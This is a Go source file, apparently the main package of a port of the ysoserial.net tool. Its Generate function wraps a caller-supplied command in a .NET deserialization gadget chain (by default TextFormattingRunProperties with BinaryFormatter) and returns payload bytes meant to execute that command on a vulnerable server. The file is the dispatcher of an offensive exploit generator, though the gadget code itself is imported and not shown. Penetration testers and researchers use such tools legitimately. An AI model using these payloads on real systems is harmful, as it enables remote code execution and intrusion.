package dotnet

import (
	"fmt"
	"github.com/esonhugh/ysoysoserial.net/dotnet/formatters"
	"github.com/esonhugh/ysoysoserial.net/dotnet/gadgetchains"
)

const (
	DEFAULT_FORMATTER    = formatters.FORMATTER_BINARY
	DEFAULT_GADGET_CHAIN = gadgetchains.GADGET_CHAIN_TEXTFORMATTINGRUNPROPERTIES
)

func Generate(cmd string, gadgetChain gadgetchains.GadgetChainType, formatter formatters.FormatterType) ([]byte, error) {
	if gadgetChain == "" {
		gadgetChain = DEFAULT_GADGET_CHAIN
	}
	if formatter == "" {
		formatter = DEFAULT_FORMATTER
	}
	stream, err := generateGadgetChain(cmd, gadgetChain)
	if err != nil {
		return nil, err
	}
	return generateFormatted(stream, formatter)
}

func generateFormatted(stream gadgetchains.ISerializedStream, formatter formatters.FormatterType) ([]byte, error) {
	f, ok := formatters.Formatters[formatter]
	if !ok {
		return nil, fmt.Errorf("the specified formatter is not implemented: %s", formatter)
	}
	return f.Generate(stream)
}

func generateGadgetChain(cmd string, gadgetChain gadgetchains.GadgetChainType) (gadgetchains.ISerializedStream, error) {
	gc, ok := gadgetchains.GadgetChains[gadgetChain]
	if !ok {
		return nil, fmt.Errorf("the specified gadget chain is not implemented: %s", gadgetChain)
	}
	return gc.Generate(cmd)
}
